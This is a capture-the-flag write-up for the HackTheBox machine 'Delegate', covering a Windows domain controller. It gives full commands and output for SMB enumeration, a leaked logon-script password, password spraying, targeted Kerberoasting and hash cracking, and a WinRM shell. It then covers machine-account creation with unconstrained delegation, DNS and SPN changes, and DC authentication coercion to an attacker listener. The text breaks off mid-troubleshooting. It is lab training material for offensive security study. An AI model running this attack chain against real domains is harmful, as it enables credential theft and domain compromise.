# HackTheBox - Delegate

| Info | Detail |
| --- | --- |
| **Machine** | Delegate |
| **OS** | Windows Server 2022 (Domain Controller) |
| **Difficulty** | Medium |
| **Target** | `10.129.87.37` (`DC1.delegate.vl`, `delegate.vl`) |


---

## Enumeration

### Port scan

Started with an Nmap scan against `10.129.87.37`, verbose output, no DNS resolution, `-Pn`, `-sSC`, a minimum packet rate, saving output to `nmap.txt`.

```bash
sudo nmap -Pn $ip -sSC -v -n --min-rate 1000 2>&1 > nmap.txt
```

The scan reported a pure Domain Controller surface. No FTP or MSSQL this time.

```text
53/tcp   open  domain
88/tcp   open  kerberos-sec
135/tcp  open  msrpc
139/tcp  open  netbios-ssn
389/tcp  open  ldap
445/tcp  open  microsoft-ds
464/tcp  open  kpasswd5
593/tcp  open  http-rpc-epmap
636/tcp  open  ldapssl
3268/tcp open  globalcatLDAP
3269/tcp open  globalcatLDAPssl
3389/tcp open  ms-wbt-server
5985/tcp open  wsman
```

### Hostname, ping, and null sessions

I added `DC1.delegate.vl` to `/etc/hosts` pointing at `10.129.87.37`, then verified name resolution.

```bash
ping DC1.delegate.vl
```

One ICMP echo request got a reply from `10.129.87.37`, TTL 127.

```bash
export dc="DC1.delegate.vl"
export domain="delegate.vl"
nxc smb $dc -u '' -p ''
nxc smb $dc -u 'guest' -p ''
```

Both an empty (null) session and a `guest` login succeeded, and `(Null Auth:True)` was reported. The `guest` share listing is what mattered.

```bash
nxc smb $dc -u 'guest' -p '' --shares
```

Share table from `nxc`.

```text
Share           Permissions     Type       Remark
-----           -----------     ----       ------
ADMIN$                          DISKTREE   Remote Admin
C$                              DISKTREE   Default share
IPC$            READ            IPC        Remote IPC
NETLOGON        READ            DISKTREE   Logon server share
SYSVOL          READ            DISKTREE   Logon server share
```

Only `IPC$`, `NETLOGON`, and `SYSVOL` were readable. `ADMIN$` and `C$` had no permission. Because `NETLOGON` and `SYSVOL` were readable, anonymous access already exposed Group Policy Preferences and logon scripts, which is what I went after next.

### Group Policy Preferences (GPP) recon

The `gpp_privileges` module finds `GptTmpl.inf` files in SYSVOL, reads them, resolves SIDs against LDAP, and lists every privilege assignment. It found `Default Domain Policy` `GptTmpl.inf` under policy `{6AC1786C-016F-11D2-945F-00C04fB984F9}`.

```bash
nxc smb $dc -u 'guest' -p '' -M gpp_privileges
```

The full output was long. The interesting picks, not exhaustive.

```text
SeAssignPrimaryTokenPrivilege: NT Authority, NT Authority
SeAuditPrivilege: NT Authority, NT Authority
SeBackupPrivilege: Server Operators, Backup Operators, Administrators
SeBatchLogonRight: BUILTIN\Performance Log Users, Backup Operators, Administrators, S-1-5-21-1484473093-3449528695-2030935120-1108
SeChangeNotifyPrivilege: BUILTIN\Pre-Windows 2000 Compatible Access, Authenticated Users, Administrators, NT Authority, NT Authority, Everyone
SeCreatePagefilePrivilege: Administrators
SeDebugPrivilege: Administrators
SeIncreaseBasePriorityPrivilege: S-1-5-90-0, Administrators
SeIncreaseQuotaPrivilege: Administrators, NT Authority, NT Authority
SeInteractiveLogonRight: Enterprise Domain Controllers, Print Operators, Server Operators, Account Operators, Backup Operators, Administrators
SeLoadDriverPrivilege: Print Operators, Administrators
SeMachineAccountPrivilege: Authenticated Users
SeNetworkLogonRight: BUILTIN\Pre-Windows 2000 Compatible Access, Enterprise Domain Controllers, Authenticated Users, Administrators, Everyone
SeProfileSingleProcessPrivilege: Administrators
SeRemoteShutdownPrivilege: Server Operators, Administrators
SeRestorePrivilege: Server Operators, Backup Operators, Administrators
SeSecurityPrivilege: Administrators
SeShutdownPrivilege: Print Operators, Server Operators, Backup Operators, Administrators
SeSystemEnvironmentPrivilege: Administrators
SeSystemProfilePrivilege: S-1-5-80-3139157870-2983391045-3678747466-658725712-1809340420, Administrators
SeSystemTimePrivilege: Server Operators, Administrators, NT Authority
SeTakeOwnershipPrivilege: Administrators
SeUndockPrivilege: Administrators
SeEnableDelegationPrivilege: S-1-5-21-1484473093-3449528695-2030935120-1108, Administrators
```

![GPP privileges showing SeEnableDelegationPrivilege for SID ending 1108](images/nxc_SeEnableDelegate.png)

Two lines stood out immediately.

1. `SeEnableDelegationPrivilege` was granted to `S-1-5-21-1484473093-3449528695-2030935120-1108` (plus Administrators), not only to Administrators. A normal user SID holding this privilege is a serious tier-zero misconfiguration.
2. `SeMachineAccountPrivilege` was granted to `Authenticated Users`, matching the `Default Domain Controllers Policy`, which later decides how I can create a machine account.

I also checked for easy GPP leftovers. `gpp_autologin` searched SYSVOL for `Registry.xml`, and `gpp_password` searched for XML files containing passwords. Nothing usable came back. The hardcoded password was not in Group Policy it was in a logon script.

```bash
nxc smb $dc -u 'guest' -p '' -M gpp_autologin
nxc smb $dc -u 'guest' -p '' -M gpp_password
```

### Spidering NETLOGON and SYSVOL

The `spider_plus` module spidered readable shares, printed share stats, and downloaded files (small files, excluding `ico`/`lnk`, output under `~/.nxc/modules/nxc_spider_plus`). `DOWNLOAD_FLAG=TRUE` made it download.

```bash
nxc smb $dc -u 'guest' -p '' -M spider_plus -o DOWNLOAD_FLAG=TRUE
```

Both `users.bat` copies (NETLOGON and `SYSVOL/delegate.vl/scripts/`) were identical.

![users.bat in NETLOGON with hardcoded credentials](images/NETLOGON_crawl.png)

```text
rem @echo off
net use * /delete /y
net use v: \\dc1\development

if %USERNAME%==A.Briggs net use h: \\fileserver\backups /user:Administrator P4ssw0rd1#123
```

So `A.Briggs` had the password `P4ssw0rd1#123`. The script even tried to map backup shares on `fileserver` using `Administrator` credentials, but that part was inside an `if %USERNAME%==A.Briggs` block, and it is irrelevant here since I never saw `fileserver`. The raw screenshot/dump rendering shows a stray `%`/padding at line end, but the working password is `P4ssw0rd1#123`, confirmed by login checks. Password spraying confirms it.

### Validating A.Briggs

With `A.Briggs` + `P4ssw0rd1#123`, I checked what it can reach.

```bash
nxc rdp $ip -u $user -p $pw
nxc ldap $ip -u $user -p $pw
nxc winrm $ip -u $user -p $pw && nxc smb $ip -u $user -p $pw --shares
```

- RDP `10.129.87.37`: `[+] delegate.vl\A.Briggs:P4ssw0rd1#123`.
- LDAP `10.129.87.37`: `[+] delegate.vl\A.Briggs:P4ssw0rd1#123`.
- SMB `10.129.87.37`: `[+]`, same shares as anonymous (nothing new).
- WINRM `10.129.87.37`: `[-] delegate.vl\A.Briggs:P4ssw0rd1#123`. Briggs can't shell in that's fine, RDP/LDAP/SMB are enough.

### SID check on A.Briggs

```bash
bloodyad --host $dc -u $user -p $pw get object 'A.Briggs' \
  --attr sAMAccountName,objectSid,distinguishedName
```

```text
distinguishedName: CN=A.Briggs,CN=Users,DC=delegate,DC=vl
objectSid: S-1-5-21-1484473093-3449528695-2030935120-1104
sAMAccountName: A.Briggs
```

![bloodyad get object for A.Briggs showing objectSid ending 1104](images/A.briggs_info.png)

`A.Briggs` SID ends `-1104`, while `SeEnableDelegationPrivilege` was granted to SID `-1108`. Briggs is **not** the account holding the delegation privilege. further more u will see `A.Briggs` has `GenericWrite` on `N.Thompson`, which is a separate edge, but it doesn't itself include `SeEnableDelegationPrivilege`. The full SID base `S-1-5-21-1484473093-3449528695-2030935120` is the domain SID `-1108` on it belongs to `N.Thompson`.

### RID + user enumeration

With A.Briggs's credentials, I dumped RIDs and users.

```bash
nxc smb $ip -u $user -p $pw --rid > rid.txt
nxc smb $ip -u $user -p $pw --users > users.txt
head rid.txt && head users.txt
```

Full output from `head rid.txt; head users.txt`. 

![Domain users and RID enumeration over SMB](images/user_enum.png)

Raw `cat rid.txt| awk -F '\' '{print $2}' | cut -d ' ' -f 1` output. 

```text
Enterprise
Administrator
Guest
krbtgt
Domain
Domain
Domain
Domain
Domain
Cert
Schema
Enterprise
Group
Read-only
Cloneable
Protected
Key
Enterprise
RAS
Allowed
Denied
DC1$
DnsAdmins
DnsUpdateProxy
A.Briggs
b.Brown
R.Cooper
J.Roberts
N.Thompson
delegation
```

I trimmed `rid.txt` into `object.txt`, with a quick `vim` cleanup.

```bash
cat rid.txt| awk -F '\' '{print $2}' | cut -d ' ' -f 1 > object.txt
```

```text
A.Briggs
b.Brown
R.Cooper
J.Roberts
N.Thompson
delegation
```

### Kerberos pre-auth check (AS-REP roasting scan)

```bash
GetNPUsers.py $domain/$user:"$pw" -request -usersfile object.txt -dc-ip $ip
```

No hash was returned.

### Password policy + password spraying

Password policy check. 

```bash
nxc smb $ip -u $user -p $pw --pass-pol
```

```text
[+] Dumping password info for domain: DELEGATE
Minimum password length: 7
Password history length: 24
Maximum password age: 41 days 23 hours 53 minutes
Password Complexity Flags: 000001
  Domain Refuse Password Change: 0
  Domain Password Store Cleartext: 0
  Domain Password Lockout Admins: 0
  Domain Password No Clear Change: 0
  Domain Password No Anon Change: 0
  Domain Password Complex: 1
Minimum password age: 1 day 4 minutes
Reset Account Lockout Counter: 30 minutes
Locked Account Duration: 30 minutes
Account Lockout Threshold: None
Forced Log off Time: Not Set
```

Spray `P4ssw0rd1#123`. 

```bash
nxc smb $ip -u object.txt -p $pw --continue-on-success
```

Sprayed `P4ssw0rd1#123` against everything in `object.txt`. One request per username, `[+]` hits continue. 

```text
[+] delegate.vl\A.Briggs:P4ssw0rd1#123
[-] delegate.vl\b.Brown:P4ssw0rd1#123 STATUS_LOGON_FAILURE
[-] delegate.vl\R.Cooper:P4ssw0rd1#123 STATUS_LOGON_FAILURE
[-] delegate.vl\J.Roberts:P4ssw0rd1#123 STATUS_LOGON_FAILURE
[-] delegate.vl\N.Thompson:P4ssw0rd1#123 STATUS_LOGON_FAILURE
[+] delegate.vl\delegation:P4ssw0rd1#123 (Guest)
```

Besides `A.Briggs`, only `delegation` accepted it, as a `(Guest)` account. `b.Brown`, `R.Cooper`, `J.Roberts`, `N.Thompson` rejected it. `delegation` accepted it but didn't add any new privilege.

![Password spraying attempt over SMB](images/no_pw_spray.png)

### BloodHound + ACL analysis

With Briggs' credentials I collected BloodHound data, including group membership, sessions, ACLs, GPOs, trusts, etc.

```bash
bloodyad --host $dc -u $user -p $pw get bloodhound
```

Collection output. `[+] Connecting to LDAP server`, `[+] Connected to LDAP server`, then `schema`, `users`, `computers`, `groups`, `GPOs`, `OUs`, `Containers`, `Domains`, `SDs`, `lookuptable`. `[+] Bloodhound data saved to 20261210T065227_Bloodhound.zip`. `[+] Found 0 trusts`. 

```bash
nxc ldap $ip -u $user -p $pw --pso
nxc ldap $ip -u $user -p $pw --gmsa
```

`nxc ldap --pso` (fine-grained Password Settings Objects): nothing returned. `nxc ldap --gmsa` (`[*] Getting GMSA Passwords`): no readable gMSA secrets. 

Shortest-path checking aside, one edge was everything. `A.Briggs` has `GenericWrite` over `N.Thompson`. Reference: [GenericWrite in Active Directory](https://www.hackingarticles.in/genericwrite-active-directory-abuse/).

![A.Briggs has GenericWrite over N.Thompson](images/GenericWrite.png)

`GenericWrite` means Briggs can write most attributes of Thompson. The precise check that matters here is `servicePrincipalName` for targeted Kerberoasting on a user, BloodHound would call a `servicePrincipalName`-only write `WriteSPN`, but `GenericWrite` covers it. It doesn't imply `SeEnableDelegationPrivilege`, and it isn't enough for `TRUSTED_FOR_DELEGATION` unless paired with that privilege. `GenericAll` would add DACL + ownership + protected attribute control. 

Accounts with `adminCount=1`. 

```bash
nxc ldap $ip -u $user -p $pw --admin-count
```

```text
Administrator
krbtgt
N.Thompson
```

![nxc ldap --admin-count listing Administrator, krbtgt, and N.Thompson](images/adm_count.png)

`N.Thompson` has `adminCount: 1`, which usually means it was (or is) in a protected group membership check shows current groups. `adminCount` doesn't itself grant `SeEnableDelegationPrivilege` that came from the GPO `Privilege Rights` assignment. But it reinforces that Thompson isn't a throwaway account. `adminCount` output doesn't list `A.Briggs`. 

```bash
nxc ldap $ip -u $user -p $pw -M groupmembership -o USER="N.Thompson"
```

```text
delegation admins
Remote Management Users
Domain Users
```

![delegation admins group membership](images/delegation_admin_group.png)

![nxc ldap groupmembership for N.Thompson](images/nxc_NThompson.png)

So `N.Thompson` is in `delegation admins`, `Remote Management Users`, `Domain Users`. The `delegation admins` group in BloodHound exists in `CN=Users,DC=delegate,DC=vl`, `S-1-5-21-1484473093-3449528695-2030935120-1121`, owner `-512`, created `2023-09-16` its other member shown was `J.Roberts`. 

Additional query on N.Thompson attributes as Briggs. 

```bash
bloodyad --host $ip -u $user -p $pw get object "$user1"   # $user1 = N.Thompson
```

Full output returned. 

```text
distinguishedName: CN=N.Thompson,CN=Users,DC=delegate,DC=vl
accountExpires: 1601-01-01 00:00:00+00:00
adminCount: 1
badPasswordTime: 2026-12-10 07:05:24.355402+00:00
badPwdCount: 0
cn: N.Thompson
codePage: 0
countryCode: 0
dSCorePropagationData: 2023-09-09 16:07:14+00:00
instanceType: 4
lastLogoff: 1601-01-01 00:00:00+00:00
lastLogon: 2026-12-10 07:31:35.854116+00:00
lastLogonTimestamp: 2026-12-10 07:31:35.854116+00:00
logonCount: 11
logonHours: ////////////////////////////
memberOf: CN=delegation admins,CN=Users,DC=delegate,DC=vl CN=Remote Management Users,CN=Builtin,DC=delegate,DC=vl
nTSecurityDescriptor: O:S-1-5-21-1484473093-3449528695-2030935120-512G:S-1-5-21-1484473093-3449528695-2030935120-512D:PAI(OARP4c164200-20c0-11d0-a768-00aa006e05294828cc14-1437-45bc-9b07-ad6f015e5f28S-1-5-32-554)(OARP4c164200-20c0-11d0-a768-00aa006e0529bf967aba-0de6-11d0-a285-00aa003049e2S-1-5-32-554)(OARP5f202010-79a5-11d0-9020-00c04fc2d4cf4828cc14-1437-45bc-9b07-ad6f015e5f28S-1-5-32-554)(OARP5f202010-79a5-11d0-9020-00c04fc2d4cfbf967aba-0de6-11d0-a285-00aa003049e2S-1-5-32-554)(OARPbc0ac240-79a9-11d0-9020-00c04fc2d4cf4828cc14-1437-45bc-9b07-ad6f015e5f28S-1-5-32-554)(OARPbc0ac240-79a9-11d0-9020-00c04fc2d4cfbf967aba-0de6-11d0-a285-00aa003049e2S-1-5-32-554)(OARP59ba2f42-79a2-11d0-9020-00c04fc2d3cf4828cc14-1437-45bc-9b07-ad6f015e5f28S-1-5-32-554)(OARP59ba2f42-79a2-11d0-9020-00c04fc2d3cfbf967aba-0de6-11d0-a285-00aa003049e2S-1-5-32-554)(OARP037088f8-0ae1-11d2-b422-00a0c968f9394828cc14-1437-45bc-9b07-ad6f015e5f28S-1-5-32-554)(OARP037088f8-0ae1-11d2-b422-00a0c968f939bf967aba-0de6-11d0-a285-00aa003049e2S-1-5-32-554)(OA0x30bf967a7f-0de6-11d0-a285-00aa003049e2S-1-5-21-1484473093-3449528695-2030935120-517)(OARP46a9b11d-60ae-405a-b7e8-ff8a58d456d2S-1-5-32-560)(OA0x306db69a1c-9422-11d1-aebd-0000f80367c1S-1-5-32-561)(OA0x305805bc62-bdc9-4428-a5e2-856a0f4c185eS-1-5-32-561)(OA0x200944828cc14-1437-45bc-9b07-ad6f015e5f28S-1-5-32-554)(OA0x20094bf967aba-0de6-11d0-a285-00aa003049e2S-1-5-32-554)(OACRab721a53-1e2f-11d0-9819-00aa0040529bS-1-1-0)(OACRab721a53-1e2f-11d0-9819-00aa0040529bS-1-5-10)(OACI0x13091e647de-d96f-4b70-9557-d63ff4f3ccd8S-1-5-10)(A0x20028S-1-5-21-1484473093-3449528695-2030935120-1104)(A0xe01bfS-1-5-21-1484473093-3449528695-2030935120-512)(A0xe01bfS-1-5-21-1484473093-3449528695-2030935120-519)(A0xf01bfS-1-5-32-544)(A0x20094S-1-5-11)(A0xf01ffS-1-5-18)
name: N.Thompson
objectCategory: CN=Person,CN=Schema,CN=Configuration,DC=delegate,DC=vl
objectClass: top person organizationalPerson user
objectGUID: f69c04a3-d923-4488-ad3e-b11420ebba16
objectSid: S-1-5-21-1484473093-3449528695-2030935120-1108
primaryGroupID: 513
pwdLastSet: 2023-09-09 15:17:16.247260+00:00
sAMAccountName: N.Thompson
sAMAccountType: 805306368
uSNChanged: 159893
uSNCreated: 16476
userAccountControl: NORMAL_ACCOUNT DONT_EXPIRE_PASSWORD
```

---

## Initial Foothold

### Targeted Kerberoasting

Since Briggs has `GenericWrite` over Thompson but not a readable SPN, I used **targeted Kerberoasting**. `targetedKerberoast.py` temporarily adds an SPN to a target user, requests a TGS for it, prints the Kerberos TGS-REP hash, then removes the SPN again automatically. 

I downloaded it. 

```bash
curl -o targetedKerberoast.py \
  https://raw.githubusercontent.com/ShutdownRepo/targetedKerberoast/refs/heads/main/targetedKerberoast.py
```

```bash
targetedKerberoast.py --dc-ip $ip -v -d $domain -u $user -p $pw
```

```text
[*] Starting kerberoast attacks
[*] Fetching usernames from Active Directory with LDAP
[VERBOSE] SPN added successfully for (N.Thompson)
[+] Printing hash for (N.Thompson)
$krb5tgs$23$*N.Thompson$DELEGATE.VL$delegate.vl/N.Thompson$...   (full hash saved to hash.txt)
[VERBOSE] SPN removed successfully for (N.Thompson)
```

The raw hash format is `$krb5tgs$23$*N.Thompson$DELEGATE.VL$delegate.vl/N.Thompson$<session-stuff>$<checksum>$<encrypted-part>`. Before `hashcat`, `nano hash.txt`, I saved the printed hash. The full hash in the dump runs to ~2000 hex chars what matters is mode + source. 

![targeted Kerberoasting hash for N.Thompson](images/targeted_kerberoast.png)

```bash
hashcat -a 0 -m 13100 hash.txt /opt/rockyou.txt
```

Cracked line. 

```text
$krb5tgs$23$*N.Thompson$DELEGATE.VL$delegate.vl/N.Thompson$...0de4f24cc0a9bf0:KALEB_2341
```

![hashcat recovering KALEB_2341](images/cracked.png)


### WinRM + RDP as N.Thompson, user flag

```bash
nxc winrm $ip -u $user1 -p $pw1
nxc rdp $ip -u $user1 -p $pw1
```

```text
WINRM ... [+] delegate.vl\N.Thompson:KALEB_2341 (Pwn3d!)
RDP   ... [+] delegate.vl\N.Thompson:KALEB_2341
```

![nxc winrm validation as N.Thompson, Pwn3d](images/pwned_winrm.png)

```bash
evil-winrm-py -i $ip -u $user1 -p $pw1
```

`evil-winrm-py` v1.7.0. Connected to `10.129.87.37:5985` as `N.Thompson`. 

```powershell
type ../Desktop\user.txt
whoami /all
```

```text
8cd8769662a434a3a4f70f41f5f08f9c
```

![WinRM session as N.Thompson with user.txt](images/user_txt.png)

User flag. 

```text
user.txt: 8cd8769662a434a3a4f70f41f5f08f9c
```

### What N.Thompson can actually do

Full `whoami /all`. 

User `delegate\n.thompson`, SID `S-1-5-21-1484473093-3449528695-2030935120-1108`. 

Groups. `Everyone`, `BUILTIN\Remote Management Users`, `BUILTIN\Users`, `BUILTIN\Pre-Windows 2000 Compatible Access`, `NT AUTHORITY\NETWORK`, `NT AUTHORITY\Authenticated Users`, `NT AUTHORITY\This Organization`, `DELEGATE\delegation admins`, `NT AUTHORITY\NTLM Authentication`, `Mandatory Label\Medium Plus Mandatory Level`. 

Privileges (all enabled). 

| Privilege | Meaning |
| --- | --- |
| `SeMachineAccountPrivilege` | Add workstations to domain |
| `SeChangeNotifyPrivilege` | Bypass traverse checking |
| `SeEnableDelegationPrivilege` | Enable computer and user accounts to be trusted for delegation |
| `SeIncreaseWorkingSetPrivilege` | Increase a process working set |

So N.Thompson shell access + `SeMachineAccountPrivilege` + `SeEnableDelegationPrivilege`. No local admin by itself, but enough for the unconstrained-delegation route.

---

## Privilege Escalation

### The shortcuts that don't work on N.Thompson

First, check whether anything already has delegation set up. 

```bash
nxc ldap $ip -u "$user1" -p "$pw1" --find-delegation
```

```text
[+] delegate.vl\N.Thompson:KALEB_2341
[-] No entries found!
```

No existing constrained/unconstrained delegation entries. 

```bash
bloodyad --host $dc -u "$user1" -p "$pw1" get object "$user1" --attr userAccountControl
```

```text
distinguishedName: CN=N.Thompson,CN=Users,DC=delegate,DC=vl
userAccountControl: NORMAL_ACCOUNT DONT_EXPIRE_PASSWORD
```

No `TRUSTED_FOR_DELEGATION` yet. Try setting it.

```bash
bloodyad --host $dc -u "$user" -p "$pw" add uac "$user1" -f TRUSTED_FOR_DELEGATION
```

```text
badldap.commons.exceptions.LDAPModifyException:
insufficientAccessRights for CN=N.Thompson,CN=Users,DC=delegate,DC=vl (Attr)
— Reason:(ERROR_PRIVILEGE_NOT_HELD) A required privilege is not held by the client.
```

```python
# traceback trimmed
File "/usr/share/bloodyad/bloodyAD/cli_modules/add.py", line 688, in uac
    await ldap.bloodymodify(target, {"userAccountControl": [(Change.REPLACE.value, uac)]})
File "/usr/share/bloodyad/bloodyAD/network/ldap.py", line 341, in bloodymodify
    raise err
```

Why it failed. `ERROR_PRIVILEGE_NOT_HELD` is a *privilege* problem, not an ACL-write problem. BloodHound shows Briggs has `GenericWrite` over `N.Thompson`. But the actor in this command is **Briggs**, not Thompson. Briggs can modify Thompson's attributes, but he doesn't hold `SeEnableDelegationPrivilege`. To modify a UAC flag like `TRUSTED_FOR_DELEGATION`, Windows checks BOTH. 

1. **ACL on the target object.** Can the caller write `userAccountControl` / this attribute on N.Thompson? Briggs has `GenericWrite` on N.Thompson. N.Thompson itself has `WRITE` on his own object per `get writable`. But write-on-object doesn't satisfy the separate actor-privilege check. 
2. **Actor privilege.** Does the caller hold `SeEnableDelegationPrivilege`? Briggs does not. **Thompson does**, but only Thompson can leverage it if he's the one making the change. 

`$user1`/`$pw1` are Thompson creds but the command i uses `$user`/`$pw`. In my output says `ERROR_PRIVILEGE_NOT_HELD`, i.e. actor didn't have `SeEnableDelegationPrivilege`. It doesn't say `ERROR_DS_INSUFF_ACCESS_RIGHTS`.

Briggs' write permission doesn't remove Thompson's `SeEnableDelegationPrivilege`, because the privilege is attached to the *account calling LDAP*, not to the *object being modified*. And Briggs can't "borrow" Thompson's privilege. Since only Briggs can write N.Thompson and only Thompson has the privilege, neither has both on N.Thompson. Cleanest fix matching what the dump shows later is have Thompson create `WAKAMIYA$`, which makes Thompson owner/creator + write access on the new object, and then let **Thompson** run `add uac 'WAKAMIYA$'`. Or have any `SeEnableDelegationPrivilege` holder run it on an object they can write. 

### Preparing an account I control

```bash
bloodyad --host $ip -u $user1 -p $pw1 get writable
```

- `S-1-5-11` (`Authenticated Users`, ForeignSecurityPrincipals): `WRITE`.
- `CN=N.Thompson,CN=Users,DC=delegate,DC=vl`: `WRITE`. 
- `DC=Delegate.vl,CN=MicrosoftDNS,DC=DomainDnsZones,DC=delegate,DC=vl`: `CREATE_CHILD`. 

But DNS zones being writable doesn't equal computer-object creation. Check MAQ. 

```bash
nxc ldap $ip -u $user1 -p $pw1 -M maq
```

```text
MachineAccountQuota: 10
(GPO) "Default Domain Controllers Policy" [DN: OU=Domain Controllers,DC=delegate,DC=vl] [Link order: 1]
    - "Authenticated Users" (S-1-5-11)
SeMachineAccountPrivilege granted to "Authenticated Users" (S-1-5-11)
No container grants CreateChild on computer objects
```

![MAQ value and privileges from nxc](images/SeMachineAccount.png)

Reading the MAQ output carefully, `MachineAccountQuota=10` means any authenticated user can create up to 10 computer accounts in the default domain naming context **if** nothing else blocks. But `nxc` then checked containers granting `CreateChild` for computer objects, and none did. No container granting `CreateChild` for computer objects doesn't mean MAQ is zero it means the straightforward LDAP `add computer` path against existing containers isn't open. `SeMachineAccountPrivilege` is a *privilege*, separate from `CreateChild` ACL. `N.Thompson` has it (from `whoami /all` + `nxc maq` output showing `Authenticated Users` holds it in policy his `whoami /all` shows it enabled). 

No container grants `CreateChild` for computer objects over LDAP don't use the LDAP method use SAMR (default `addcomputer.py`), because SAMR uses `SeMachineAccountPrivilege`.


```bash
addcomputer.py $domain/$user1:$pw1 \
  -computer-name 'WAKAMIYA$' -computer-pass 'Wakamiya123@!' \
  -dc-ip $ip -method SAMR
```

```text
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies
[*] Successfully added machine account WAKAMIYA$ with password Wakamiya123@!.
```

![add comp](images/nxc_query.png)

```bash
bloodyad --host $ip -u $user1 -p $pw1 add uac 'WAKAMIYA$' -f TRUSTED_FOR_DELEGATION
```

```text
[+] ['TRUSTED_FOR_DELEGATION'] property flags added to WAKAMIYA$'s userAccountControl
```

makesure

![nxc ldap --find-delegation check](images/ncx_find-deleg.png)

`WAKAMIYA$` was created by N.Thompson (as SAMR machine-account creation made him creator/owner with write access), and N.Thompson holds `SeEnableDelegationPrivilege`. `add uac` toggled `TRUSTED_FOR_DELEGATION` instead of replacing every UAC bit in bloodyAD, `add uac -f` adds flag(s). 

### SPN, DNS registration, krbrelayx, coercion, Kerberos gotcha

My attack host. 

```text
attacker name   attacker.delegate.vl
attacker IP     10.10.15.222   (my tun0)
target DC       DC1.delegate.vl
listener        krbrelayx on 10.10.15.222
machine account WAKAMIYA$
machine secret  Wakamiya123@!
```

I need `WAKAMIYA$` to own Kerberos service tickets for a name pointing at my host. `addspn.py` can edit `servicePrincipalName`, `msDS-AdditionalDnsHostName`, etc. 

```bash
addspn.py -u 'delegate.vl\N.Thompson' -p $pw1 \
  -t 'WAKAMIYA$' -s 'HOST\attacker.delegate.vl' -a "$dc"
```

```text
[+] Bind OK
[+] Found modification target
[+] SPN Modified successfully
```

Then `dnstool.py` to add an A record `attacker.delegate.vl -> 10.10.15.222` in AD-integrated DNS. `dnstool.py` uses DNS update/AD LDAP depending version printed `[+] LDAP operation completed successfully`. 

```bash
dnstool.py -u 'delegate.vl\N.Thompson' -p $pw1 \
  -r 'attacker.delegate.vl' -d 10.10.15.222 --action add "$ip"
```

```text
[+] Bind OK
[*] Adding new record
[+] LDAP operation completed successfully
```

![DNS record added, first nslookup still NXDOMAIN](images/nslookup.png)

The first `nslookup attacker.delegate.vl $ip` screenshot shows `can't find attacker.delegate.vl: NXDOMAIN`, because AD DNS replication lags a moment. the next 3 mins, the retry resolved. (keep trying/spam nslookup to confirm it worked)

```text
Name:   attacker.delegate.vl
Address: 10.10.15.222
```

I want the DC to request Kerberos service tickets encrypted for `WAKAMIYA$`, not NTLM. So krbrelayx listens on SMB 445, DNS 53, HTTP 80 in export mode, with known machine-account secrets. 

```bash
sudo env "PATH=$PATH" krbrelayx.py -ip 10.10.15.222 \
  --krbsalt 'DELEGATE.VLhostwakamiya' --krbpass 'Wakamiya123@!'
```

```text
[*] Running in export mode (all tickets will be saved to disk). Works with unconstrained delegation attack only.
[*] Running in unconstrained delegation abuse mode using the specified credentials.
[*] Setting up SMB Server
[*] Setting up DNS Server
[*] Setting up HTTP Server on port 80
[*] Servers started, waiting for connections
```

![krbrelayx running in unconstrained delegation abuse mode](images/krbrelay.png)

**Kerberos salt check.** AD Kerberos RC4/etype-23 doesn't need salt for RC4, but krbrelayx needs matching keys/salt when converting/relaying Kerberos material. The printed salt `DELEGATE.VLhostwakamiya` matches krbrelayx's rule for machine accounts. Realm = `DELEGATE.VL` uppercase `host` lowercase computer name lowercase without `$`. `DELEGATE.VL` + `host` + `wakamiya`. Machine account password `Wakamiya123@!`. 

### Coercion attempts

First, does `nxc`'s `coerce_plus` module see vulnerable coercion primitives? 

```bash
nxc smb $ip -u $user1 -p $pw1 -M coerce_plus
```

```text
VULNERABLE, DFSCoerce
VULNERABLE, PetitPotam
VULNERABLE, PrinterBug
VULNERABLE, PrinterBug
VULNERABLE, MSEven
```

![nxc coerce_plus module listing vulnerable coercion methods](images/nxc_coerce_module.png)

Because `nxc` reports several methods vulnerable, I try to trigger DC1 to authenticate to my listener.

**Failure #1 with listener=IP.**

```bash
nxc smb 10.129.87.37 -u N.Thompson -p 'KALEB_2341' \
  -M coerce_plus -o LISTENER=10.10.15.222
```

The `nxc` side prints `[+] Exploit Success, ...` for several coercion RPCs. But krbrelayx on my side only sees NTLM. 

```text
[*] SMBD: Received connection from 10.129.87.37
[-] Unsupported MechType 'NTLMSSP - Microsoft NTLM Security Support Provider'
```

Again and again, `Unsupported MechType 'NTLMSSP - Microsoft NTLM Security Support Provider'`. No `Got ticket for DC1$...`. The DC comes to my listener it just offers NTLM. krbrelayx runs in *Kerberos* unconstrained delegation mode it rejects NTLM because it can't turn NTLM into a Kerberos forwarded TGT, and it doesn't relay NTLM in this mode. 

![Coercion failed, krbrelayx only received NTLM](images/coercion_failed.png)

Also observed in `coercion` output while coercion was firing. `[!] (NO_AUTH_RECEIVED)` + `[!] (RPC_S_ACCESS_DENIED)` on `MS-RPRN`, `[+] (ERROR_BAD_NETPATH)` on `MS-EFSR`, and `[+] Exploit Success, ...`. `RPC_S_ACCESS_DENIED` / `NO_AUTH_RECEIVED` doesn't prove no authentication it proves no *acceptable* authentication. The target name used inside UNC paths is `\\attacker.delegate.vl`, generated by coercer. 

The coercion attempt failed and needed fixing. What was checked + fixed.

```bash
# remove any bad SPN/ADDNSHN values, re-add HOST, verify
addspn.py -u 'delegate.vl\N.Thompson' -p 'KALEB_2341' -t 'WAKAMIYA$' \
  -r -s 'HOST/attacker.delegate.vl' 10.129.87.37
addspn.py -u 'delegate.vl\N.Thompson' -p 'KALEB_2341' -t 'WAKAMIYA$' \
  -r -a -s 'attacker.delegate.vl' 10.129.87.37
addspn.py -u 'delegate.vl\N.Thompson' -p 'KALEB_2341' -t 'WAKAMIYA$' \
  -s 'HOST/attacker.delegate.vl' -a 10.129.87.37
addspn.py -u 'delegate.vl\N.Thompson' -p 'KALEB_2341' -t 'WAKAMIYA$' -q 10.129.87.37
```

```text
[+] SPN Modified successfully
DN: CN=WAKAMIYA,CN=Computers,DC=delegate,DC=vl
    msDS-AdditionalDnsHostName: attacker.delegate.vl
    sAMAccountName: WAKAMIYA$
```

**Failure #2 `KDC_ERR_S_PRINCIPAL_UNKNOWN`.** 

```bash
getST.py -dc-ip 10.129.87.37 -spn 'HOST/attacker.delegate.vl' \
  'delegate.vl/N.Thompson:KALEB_2341'
```

```text
[*] Getting TGT for user
[*] Getting ST for user
Kerberos SessionError: KDC_ERR_S_PRINCIPAL_UNKNOWN(Server not found in Kerberos database)
```

